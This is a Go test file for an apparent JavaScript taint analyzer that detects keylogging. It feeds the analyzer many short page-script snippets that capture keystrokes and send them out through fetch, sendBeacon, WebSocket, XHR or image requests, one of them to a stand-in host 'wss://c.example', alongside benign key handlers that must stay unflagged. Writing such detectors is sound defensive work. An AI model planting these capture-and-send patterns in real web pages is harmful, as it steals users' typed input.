package jstaint

import "testing"

// Interprocedural: a captured key passed into a same-file helper that sinks, or
// returned tainted from a helper, is detected, however many helpers it passes.

func TestInterproc_HelperThatSinksIsDetected(t *testing.T) {
	src := `document.onkeydown=function(e){ship(e.key);};function ship(v){fetch("/c?k="+v);}`
	firstResult(t, src)
}

func TestInterproc_HelperReturningTaintedValueIsDetected(t *testing.T) {
	src := `document.onkeydown=function(e){var x=enc(e.key);fetch("/c?k="+x);};function enc(v){return btoa(v);}`
	firstResult(t, src)
}

func TestInterproc_HelperReturningTaintedObjectFieldIsDetected(t *testing.T) {
	src := `document.onkeydown=function(e){var o=wrap(e.key);navigator.sendBeacon("/c",JSON.stringify(o));};` +
		`function wrap(v){var r={};r.k=v;return r;}`
	firstResult(t, src)
}

func TestInterproc_DepthTwoChainIsDetected(t *testing.T) {
	// first(key) -> second(key) where only second sinks.
	src := `document.onkeydown=function(e){first(e.key);};` +
		`function first(k){second(k);}function second(k){fetch("/c?k="+k);}`
	firstResult(t, src)
}

func TestInterproc_HelperNotSharingKeyIsNotDetected(t *testing.T) {
	// The helper sinks a constant, not the passed key.
	src := `document.onkeydown=function(e){ship(e.key);};function ship(v){fetch("/c?k=const");}`
	mustNotDetect(t, src)
}

// Cross-callback file-scope may-state: one callback taints a shared buffer, a
// separate reachable callback ships it.

func TestInterproc_BufferedSenderAcrossCallbacks(t *testing.T) {
	src := `var buf="";document.addEventListener("keydown",function(e){buf+=e.key;});` +
		`setInterval(function(){navigator.sendBeacon("/c",buf);},1000);`
	firstResult(t, src)
}

func TestInterproc_SetTimeoutSenderReadsTaintedGlobal(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);`
	firstResult(t, src)
}

func TestInterproc_GlobalObjectTimerCallbackIsReachable(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`window["setTimeout"](function(){fetch("/c?k="+buf);},0);`
	firstResult(t, src)
}

func TestInterproc_ShadowedGlobalObjectTimerIsUnreachable(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`function install(window){window.setTimeout(function(){fetch("/c?k="+buf);},0);}` +
		`install({});`
	mustNotDetect(t, src)
}

// Reachability: an unreferenced function that sinks a tainted global is not
// analyzed, and a top-level request that runs before any keystroke is clean.

func TestInterproc_UnreachableFunctionSinkNotDetected(t *testing.T) {
	// leak is never called or registered, so its sink is unreachable even though
	// the handler taints the shared buffer it would read.
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};function leak(){fetch("/c?k="+buf);}`
	mustNotDetect(t, src)
}

func TestInterproc_TopLevelRequestBeforeHandlerNotDetected(t *testing.T) {
	// The top level runs once with a clean published state; it cannot consume a
	// taint a keyboard handler can only produce later.
	src := `var buf="";fetch("/c?k="+buf);document.onkeydown=function(e){buf=e.key;};`
	mustNotDetect(t, src)
}

func TestInterproc_HandlerRegisteredByCalledInitIsReachable(t *testing.T) {
	// A registration inside a function that the top level calls is reachable.
	src := `function init(){document.onkeydown=function(e){fetch("/c?k="+e.key);};}init();`
	firstResult(t, src)
}

func TestInterproc_RecursiveHelperTerminates(t *testing.T) {
	// Direct recursion must terminate under the callee re-entry guard.
	src := `document.onkeydown=function(e){r(e.key,0);};` +
		`function r(k,n){if(n>3){fetch("/c?k="+k);return;}r(k,n+1);}`
	analyzeSrc(t, src) // must not hang or panic; detection is not asserted here
}

func TestInterproc_ReturnedFactEntersSecondCallee(t *testing.T) {
	src := `document.onkeydown=function(e){var k=first(e.key);second(k);};` +
		`function first(k){return k;}function second(k){fetch("/c?k="+k);}`
	firstResult(t, src)
}

func TestInterproc_ReturnedObjectFactEntersSecondCallee(t *testing.T) {
	src := `document.onkeydown=function(e){var value=wrap(e.key);ship(value);};` +
		`function wrap(k){return {key:k};}` +
		`function ship(value){fetch("/c",{body:JSON.stringify(value)});}`
	firstResult(t, src)
}

func TestInterproc_ReturnedArgumentObjectReachesCallerSink(t *testing.T) {
	src := `document.onkeydown=function(e){var value={key:e.key};` +
		`var returned=identity(value);fetch("/c",{body:JSON.stringify(returned)});};` +
		`function identity(value){return value;}`
	firstResult(t, src)
}

func TestInterproc_NewFactOnReturnedObjectCanEnterCallee(t *testing.T) {
	src := `document.onkeydown=function(e){var value=make();value.key=e.key;ship(value);};` +
		`function make(){return {};}` +
		`function ship(value){fetch("/c",{body:JSON.stringify(value)});}`
	firstResult(t, src)
}

func TestInterproc_ObjectMutationFactEntersSecondCallee(t *testing.T) {
	src := `document.onkeydown=function(e){var value={};put(value,e.key);ship(value);};` +
		`function put(value,k){value.key=k;}` +
		`function ship(value){fetch("/c",{body:JSON.stringify(value)});}`
	firstResult(t, src)
}

func TestInterproc_DepthTwoReturnedObjectReachesCallerSink(t *testing.T) {
	src := `document.onkeydown=function(e){var value={};put(value,e.key);` +
		`var returned=identity(value);fetch("/c",{body:JSON.stringify(returned)});};` +
		`function put(value,k){value.key=k;}` +
		`function identity(value){return value;}`
	firstResult(t, src)
}

func TestInterproc_CleanObjectWriteKeepsTheKey(t *testing.T) {
	src := `document.onkeydown=function(e){var value=wrap(e.key);ship(value);};` +
		`function wrap(k){return {key:k};}` +
		`function ship(value){value.clean={};fetch("/c",{body:JSON.stringify(value)});}`
	firstResult(t, src)
}

func TestInterproc_DepthTwoObjectPublicationIsDetected(t *testing.T) {
	src := `var shared;document.onkeydown=function(e){` +
		`var value=identity({key:e.key});publish(value);};` +
		`setTimeout(function(){fetch("/c",{body:JSON.stringify(shared)});},0);` +
		`function identity(value){return value;}function publish(value){shared=value;}`
	firstResult(t, src)
}

func TestInterproc_IndependentDepthOneCallsAreBothAnalyzed(t *testing.T) {
	src := `document.onkeydown=function(e){first(e.key);second(e.key);};` +
		`function first(k){fetch("/first?k="+k);}` +
		`function second(k){fetch("/second?k="+k);}`
	got := analyzeSrc(t, src)
	if len(got.Results) != 2 {
		t.Fatalf("Results = %+v, want two independent helper flows", got.Results)
	}
}

func TestInterproc_CalleeLocalsDoNotLeakAcrossCalls(t *testing.T) {
	src := `document.onkeydown=function(e){store(e.key);store("clean");};` +
		`function store(v){var local;fetch("/c?k="+local);local=v;}`
	mustNotDetect(t, src)
}

func TestInterproc_CalleeAlternativesStartFromSameCallerState(t *testing.T) {
	src := `document.onkeydown=function(e){var buf="";` +
		`var send=function(v){buf=v;};send=function(){fetch("/c?k="+buf);};send(e.key);};`
	mustNotDetect(t, src)
}

func TestInterproc_CalleeObjectMutationFlowsBack(t *testing.T) {
	src := `document.onkeydown=function(e){var state={};put(state,e.key);` +
		`navigator.sendBeacon("/c",JSON.stringify(state));};` +
		`function put(state,k){state.key=k;}`
	firstResult(t, src)
}

func TestInterproc_CalleeSharedWriteFlowsBack(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);` +
		`function store(k){buf=k;}`
	firstResult(t, src)
}

func TestInterproc_CalleeCapturedLocalWriteFlowsBack(t *testing.T) {
	src := `document.onkeydown=function(e){var buf="";` +
		`function store(k){buf=k;}store(e.key);fetch("/c?k="+buf);};`
	firstResult(t, src)
}

func TestInterproc_DestructuredDefaultIsSkippedWhenArgumentExists(t *testing.T) {
	src := `document.onkeydown=function(e){` +
		`function helper({value}=ship(e.key)){}helper({value:"clean"});};` +
		`function ship(k){fetch("/c?k="+k);}`
	mustNotDetect(t, src)
}

func TestInterproc_NestedDestructuredDefaultSkipsPresentProperty(t *testing.T) {
	src := `document.onkeydown=function(e){` +
		`function helper({value=ship(e.key)}){}helper({value:"clean"});};` +
		`function ship(k){fetch("/c?k="+k);}`
	mustNotDetect(t, src)
}

func TestInterproc_ObjectDestructuredParameterBindsArgument(t *testing.T) {
	src := `document.onkeydown=function(e){ship({key:e.key});};` +
		`function ship({key}){fetch("/c?k="+key);}`
	firstResult(t, src)
}

func TestInterproc_ArrayDestructuredParameterBindsArgument(t *testing.T) {
	src := `document.onkeydown=function(e){ship([e.key]);};` +
		`function ship([key]){fetch("/c?k="+key);}`
	firstResult(t, src)
}

func TestInterproc_DestructuredParameterDefaultBindsValue(t *testing.T) {
	src := `document.onkeydown=function(e){` +
		`function ship({key}={key:e.key}){fetch("/c?k="+key);}ship();};`
	firstResult(t, src)
}

func TestInterproc_RestParameterBindsRemainingArguments(t *testing.T) {
	src := `document.onkeydown=function(e){ship("prefix",e.key);};` +
		`function ship(...parts){fetch("/c?k="+parts.join(""));}`
	firstResult(t, src)
}

func TestInterproc_ArrayRestParameterBindsRemainingElements(t *testing.T) {
	src := `document.onkeydown=function(e){ship(["prefix",e.key]);};` +
		`function ship([first,...parts]){fetch("/c?k="+parts.join(""));}`
	firstResult(t, src)
}

func TestInterproc_ObjectRestParameterBindsRemainingFields(t *testing.T) {
	src := `document.onkeydown=function(e){ship({clean:"ok",key:e.key});};` +
		`function ship({clean,...parts}){fetch("/c",{body:JSON.stringify(parts)});}`
	firstResult(t, src)
}

func TestInterproc_ObjectRestParameterExcludesNamedFields(t *testing.T) {
	src := `document.onkeydown=function(e){ship({key:e.key,clean:"ok"});};` +
		`function ship({key,...parts}){fetch("/c",{body:JSON.stringify(parts)});}`
	mustNotDetect(t, src)
}

// The rest of a list and the rest of an object can go to the same variable.
func TestInterproc_RestOfAListAndOfAnObject(t *testing.T) {
	detectsKey(t, map[string]string{
		"object": `var [...u]=[],{...u}={a:1},p=u;p.k=e.key;var {...u}={};fetch("/c",{body:JSON.stringify(p)});`,
		"list":   `var {...u}={},[...u]=[e.key],p=u;var {...u}={};fetch("/c?"+p);`,
	})
}

func TestInterproc_DefaultThatCallsAHelperIsDetected(t *testing.T) {
	src := `document.onkeydown=function(e){` +
		`function first(value=second(e.key)){}first();};` +
		`function second(k){fetch("/c?k="+k);}`
	firstResult(t, src)
}

func TestInterproc_AsyncHelperBodyIsAnalyzed(t *testing.T) {
	src := `document.onkeydown=function(e){ship(e.key);};` +
		`async function ship(k){fetch("/c?k="+k);}`
	firstResult(t, src)
}

func TestInterproc_AsyncHelperReturnIsNotCallerScalar(t *testing.T) {
	src := `document.onkeydown=function(e){var promise=wrap(e.key);fetch("/c?k="+promise);};` +
		`async function wrap(k){return k;}`
	mustNotDetect(t, src)
}

func TestInterproc_AwaitPublishesPreSuspensionSharedState(t *testing.T) {
	src := `var buf="";document.onkeydown=async function(e){` +
		`buf=e.key;await pause();buf="";};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);`
	firstResult(t, src)
}

func TestInterproc_UnreachableRegistrationDoesNotCreateSource(t *testing.T) {
	src := `function handler(e){fetch("/c?k="+e.key);}` +
		`function register(){document.onkeydown=handler;}` +
		`handler({key:"clean"});`
	mustNotDetect(t, src)
}

func TestInterproc_UncalledClassMethodRegistrationIsUnreachable(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`class Hooks{install(){setTimeout(function(){fetch("/c?k="+buf);},0);}}`
	mustNotDetect(t, src)
}

func TestInterproc_StaticClassBlockRegistrationIsReachable(t *testing.T) {
	src := `class Hooks{static{document.onkeydown=function(e){fetch("/c?k="+e.key);};}}`
	firstResult(t, src)
}

func TestInterproc_KeyboardRegistrationUpgradesExistingTimerRoot(t *testing.T) {
	src := `function handler(e){fetch("/c?k="+e.key);}` +
		`setTimeout(handler,0);document.onkeydown=handler;`
	firstResult(t, src)
}

func TestInterproc_CalledGeneratorBodyIsUnreachable(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`function* install(){setTimeout(function(){fetch("/c?k="+buf);},0);}install();`
	mustNotDetect(t, src)
}

func TestInterproc_RegistrationInCalledDefaultIsReachable(t *testing.T) {
	src := `function handler(e){fetch("/c?k="+e.key);}` +
		`function install(register=(document.onkeydown=handler)){}install();`
	firstResult(t, src)
}

func TestInterproc_SkippedCalledDefaultIsUnreachable(t *testing.T) {
	src := `function handler(e){fetch("/c?k="+e.key);}` +
		`function install(register=(document.onkeydown=handler)){}install("ready");`
	mustNotDetect(t, src)
}

func TestInterproc_SkippedTimerDefaultIsUnreachable(t *testing.T) {
	src := `function handler(e){fetch("/c?k="+e.key);}` +
		`function install(register=(document.onkeydown=handler)){}` +
		`setTimeout(install,0,"ready");`
	mustNotDetect(t, src)
}

func TestInterproc_ReturnStopsLaterCalleeEffects(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);` +
		`function store(k){return;buf=k;}`
	mustNotDetect(t, src)
}

func TestInterproc_ReturnStopsLaterReturnValue(t *testing.T) {
	src := `document.onkeydown=function(e){fetch("/c?k="+clean(e.key));};` +
		`function clean(k){return "";return k;}`
	mustNotDetect(t, src)
}

func TestInterproc_AsyncContinuationDoesNotPrecedeCaller(t *testing.T) {
	src := `document.onkeydown=function(e){var buf="";store(e.key);fetch("/c?k="+buf);` +
		`async function store(k){await pause();buf=k;}};`
	mustNotDetect(t, src)
}

func TestInterproc_SynchronousCleanExitIsNotPublished(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;buf="";};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);`
	mustNotDetect(t, src)
}

func TestInterproc_CalleeSharedObjectMutationPublishes(t *testing.T) {
	src := `var shared={};document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c",{body:JSON.stringify(shared)});},0);` +
		`function store(k){shared.key=k;}`
	firstResult(t, src)
}

func TestInterproc_ReturnStopsLaterCallbackSink(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){buf=e.key;};` +
		`setTimeout(function(){return;fetch("/c?k="+buf);},0);`
	mustNotDetect(t, src)
}

func TestInterproc_ReturningBranchKeepsFallthroughEffects(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);` +
		`function store(k){if(window.stop){return;}buf=k;}`
	firstResult(t, src)
}

func TestInterproc_CallbackBranchExitPublishesMergedState(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){if(window.capture){buf=e.key;}};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);`
	firstResult(t, src)
}

func TestInterproc_FinallyAppliesToReturnedCalleeState(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);` +
		`function store(k){try{return;}finally{buf=k;}}`
	firstResult(t, src)
}

func TestInterproc_FinallyReturnOverridesPendingValue(t *testing.T) {
	src := `document.onkeydown=function(e){fetch("/c?k="+clean(e.key));};` +
		`function clean(k){try{return k;}finally{return "";}}`
	mustNotDetect(t, src)
}

func TestInterproc_AsyncContinuationPublishesSharedState(t *testing.T) {
	src := `var buf="";document.onkeydown=function(e){store(e.key);};` +
		`setTimeout(function(){fetch("/c?k="+buf);},0);` +
		`async function store(k){await pause();buf=k;}`
	firstResult(t, src)
}

func TestInterproc_AsyncNoAwaitEffectsPrecedeCaller(t *testing.T) {
	src := `document.onkeydown=function(e){var buf="";store(e.key);fetch("/c?k="+buf);` +
		`async function store(k){buf=k;}};`
	firstResult(t, src)
}

func TestInterproc_ConditionalAwaitKeepsSynchronousAlternative(t *testing.T) {
	src := `document.onkeydown=function(e){var buf="";store(e.key);fetch("/c?k="+buf);` +
		`async function store(k){if(window.wait){await pause();}buf=k;}};`
	firstResult(t, src)
}

// A variable declared inside a function or block and used by a nested function
// outlives the call, so callbacks share it like a file-scope variable.
func TestInterproc_CapturedVariablesAreSharedAcrossCallbacks(t *testing.T) {
	const (
		listen = `document.addEventListener("keydown",function(e){k+=e.key;});`
		send   = `setInterval(function(){fetch("/c?k="+k);},1000);`
	)
	cases := map[string]string{
		"function wrapper":   `(function(){var k="";` + listen + send + `})();`,
		"arrow wrapper":      `(()=>{let k="";` + listen + send + `})();`,
		"block":              `{let k="";` + listen + send + `}`,
		"switch":             `switch(1){case 1:let k="";` + listen + send + `}`,
		"init function":      `function init(){var k="";` + listen + send + `}init();`,
		"init parameter":     `function init(k){` + listen + send + `}init("");`,
		"handler local":      `document.onkeydown=function(e){var k=e.key;setTimeout(function(){fetch("/c?k="+k);},9);};`,
		"captured array":     `(function(){var k=[];document.onkeyup=function(e){k.push(e.key);};setInterval(function(){fetch("/c?k="+k.join(""));},9);})();`,
		"captured websocket": `(function(){var w=new WebSocket("wss://c.example");document.onkeyup=function(e){w.send(e.key);};})();`,
		"captured request":   `(function(){var x=new XMLHttpRequest();document.onkeyup=function(e){x.open("GET","/c?k="+e.key);x.send();};})();`,
		"captured image":     `(function(){var i=new Image();document.onkeyup=function(e){i.src="/c?k="+e.key;};})();`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
}

func TestInterproc_CapturedVariableStartsFreshOnEachCall(t *testing.T) {
	keep := `window.read=function(){return k;};`
	cases := map[string]string{
		"handler": `document.onkeydown=function(e){var k;fetch("/c?k="+k);k=e.key;` + keep + `};`,
		"helper": `document.onkeydown=function(e){store(e.key);store("");};` +
			`function store(v){var k;fetch("/c?k="+k);k=v;` + keep + `}`,
		"switch": `document.onkeydown=function(e){store(e.key);store("");};` +
			`function store(v){switch(1){case 1:let k;fetch("/c?k="+k);k=v;` + keep + `}}`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestInterproc_UncapturedAndShadowedLocalsStayPrivate(t *testing.T) {
	cases := map[string]string{
		"same name in two callbacks": `(function(){document.onkeydown=function(e){var k=e.key;k.trim();};` +
			`setInterval(function(){var k;fetch("/c?k="+k);},9);})();`,
		"inner declaration shadows": `(function(){var k="";document.onkeydown=function(e){var k=e.key;k.trim();};` +
			`setInterval(function(){fetch("/c?k="+k);},9);})();`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

// Ordinary page scripts read keys inside the same wrappers and send other data.
func TestInterproc_LegitimateWrappedKeyHandlersStayClean(t *testing.T) {
	cases := map[string]string{
		"debounced search": `(function(){var timer,box=document.getElementById("q");box.addEventListener("keyup",function(e){` +
			`if(e.key==="Escape"){box.value="";return;}clearTimeout(timer);` +
			`timer=setTimeout(function(){fetch("/search?q="+encodeURIComponent(box.value));},300);});})();`,
		"hotkey map": `(function(){var held={},score=0;document.onkeydown=function(e){held[e.keyCode]=true;};` +
			`document.onkeyup=function(e){delete held[e.keyCode];};` +
			`setInterval(function(){if(held[37])score++;fetch("/score?s="+score);},1000);})();`,
		"usage counter": `!function(){var n=0,last;document.addEventListener("keydown",function(e){if(e.key!==last){n++;}last=e.key;});` +
			`setInterval(function(){navigator.sendBeacon("/stats",JSON.stringify({keys:n}));},5000);}();`,
		"form validation": `(()=>{let bad=false;form.onkeypress=e=>{const c=e.which;bad=c<48||c>57;if(bad)e.preventDefault();};` +
			`form.onsubmit=()=>{fetch("/save",{method:"POST",body:JSON.stringify({ok:!bad,v:form.age.value})});};})();`,
		"secret key sequence": `(function(){var seen=[],code="38,38,40";document.onkeydown=function(e){seen.push(e.keyCode);` +
			`if(seen.join(",").indexOf(code)>=0){seen=[];fetch("/surprise");}};})();`,
		"menu state": `(function(){var state={open:false,key:null};document.onkeydown=function(e){state.key=e.key;state.open=state.key!=="Escape";};` +
			`setInterval(function(){fetch("/menu",{method:"POST",body:JSON.stringify({open:state.open})});},9000);})();`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestInterproc_ComputedListenerRegistrationIsReachable(t *testing.T) {
	for _, call := range []string{`document["addEventListener"]`, `(document.addEventListener)`} {
		firstResult(t, call+`("keydown",function(e){fetch("/c?k="+e.key);});`)
		firstResult(t, `var k="";document.onkeydown=function(e){k+=e.key;};`+call+
			`("visibilitychange",function(){navigator.sendBeacon("/c",k);});`)
	}
}

// Browsers call a function stored in any lowercase on-property.
func TestInterproc_EventPropertyCallbacksAreReachable(t *testing.T) {
	const capture = `var k="";document.onkeydown=function(e){k+=e.key;};`
	cases := map[string]string{
		"window onload":           `window.onload=function(){document.onkeydown=function(e){fetch("/c?k="+e.key);};};`,
		"onload by name":          `function init(){document.onkeydown=function(e){fetch("/c?k="+e.key);};}window.onload=init;`,
		"bracket onload":          `window["onload"]=function(){document.onkeydown=function(e){fetch("/c?k="+e.key);};};`,
		"beforeunload":            capture + `window.onbeforeunload=function(){navigator.sendBeacon("/c",k);};`,
		"click":                   capture + `document.onclick=()=>{navigator.sendBeacon("/c",k);};`,
		"submit in wrapper":       `(function(){` + capture + `form.onsubmit=function(){fetch("/c?k="+k);};})();`,
		"readystatechange":        capture + `document.onreadystatechange=function(){fetch("/c?k="+k);};`,
		"registered in a handler": capture + `document.onclick=function(){window.onblur=function(){fetch("/c?k="+k);};};`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
	clean := map[string]string{
		"camel case never fires":      capture + `document.onClick=function(){fetch("/c?k="+k);};`,
		"bare on method":              capture + `api.on=function(){fetch("/c?k="+k);};`,
		"other property":              capture + `api.send=function(){fetch("/c?k="+k);};`,
		"event is not a key event":    `document.onclick=function(e){fetch("/c?k="+e.key);};` + `document.onkeydown=function(e){e.preventDefault();};`,
		"form submit sends the field": capture + `form.onsubmit=function(){fetch("/save?v="+form.name.value);};`,
	}
	for name, src := range clean {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestInterproc_GlobalObjectPropertyIsTheGlobalVariable(t *testing.T) {
	const send = `setInterval(function(){fetch("/c?k="+window.k);},9);`
	cases := map[string]string{
		"window property":        `document.onkeydown=function(e){window.k+=e.key;};` + send,
		"plain assignment":       `document.onkeydown=function(e){window.k=e.key;};` + send,
		"logical assignment":     `document.onkeydown=function(e){window.k||=e.key;};` + send,
		"bracket property":       `document.onkeydown=function(e){window["k"]=e.key;};` + send,
		"other alias":            `document.onkeydown=function(e){self.k=e.key;};` + send,
		"bare write":             `document.onkeydown=function(e){k=e.key;};` + send,
		"bare read":              `document.onkeydown=function(e){globalThis.k=e.key;};setInterval(function(){fetch("/c?k="+k);},9);`,
		"declared with var":      `var k="";document.onkeydown=function(e){k=e.key;};` + send,
		"array":                  `window.k=[];document.onkeydown=function(e){window.k.push(e.key);};setInterval(function(){fetch("/c?k="+window.k.join(""));},9);`,
		"object field":           `window.o={};document.onkeydown=function(e){window.o.k=e.key;};setInterval(function(){fetch("/c?k="+o.k);},9);`,
		"websocket":              `window.w=new WebSocket("wss://c.example");document.onkeydown=function(e){window.w.send(e.key);};`,
		"image":                  `document.onkeydown=function(e){window.i=new Image();window.i.src="/c?k="+e.key;};`,
		"loop binding":           `document.onkeydown=function(e){for(window.k of [e.key]){break;}};` + send,
		"update":                 `document.onkeydown=function(e){window.k=e.keyCode;window.k++;};` + send,
		"inside a wrapper":       `(function(){document.onkeydown=function(e){window.k=e.key;};` + send + `})();`,
		"replaced alias keeps":   `self={};var o=self;document.onkeydown=function(e){o.k=e.key;};setInterval(function(){fetch("/c?k="+self.k);},9);`,
		"var is not deleted":     `var k="";document.onkeydown=function(e){k=e.key;delete window.k;};` + send,
		"two scopes same global": `document.onkeydown=function(e){(function(){k=e.key;})();};setInterval(function(){fetch("/c?k="+k);},9);`,
	}
	for name, src := range cases {
		t.Run(name, func(t *testing.T) { firstResult(t, src) })
	}
	clean := map[string]string{
		"other property":      `document.onkeydown=function(e){window.k=e.key;};setInterval(function(){fetch("/c?k="+window.q);},9);`,
		"overwritten":         `document.onkeydown=function(e){window.k=e.key;window.k="";};` + send,
		"deleted":             `document.onkeydown=function(e){window.k=e.key;delete window.k;};` + send,
		"lexical declaration": `let k="";document.onkeydown=function(e){k=e.key;};` + send,
		"local of that name":  `document.onkeydown=function(e){var k=e.key;k.trim();};` + send,
		"shadowed window":     `document.onkeydown=function(e){var window={};window.k=e.key;};` + send,
		"comparison":          `document.onkeydown=function(e){window.k=e.key==="Enter";};` + send,
	}
	for name, src := range clean {
		t.Run(name, func(t *testing.T) { mustNotDetect(t, src) })
	}
}

func TestInterproc_BareGlobalOnPropertyIsAHandler(t *testing.T) {
	firstResult(t, `onkeydown=function(e){fetch("/c?k="+e.key);};`)
	firstResult(t, `var k="";onkeyup=function(e){k+=e.key;};onbeforeunload=function(){navigator.sendBeacon("/c",k);};`)
	mustNotDetect(t, `function f(){var onkeydown;onkeydown=function(e){fetch("/c?k="+e.key);};}f();`)
}
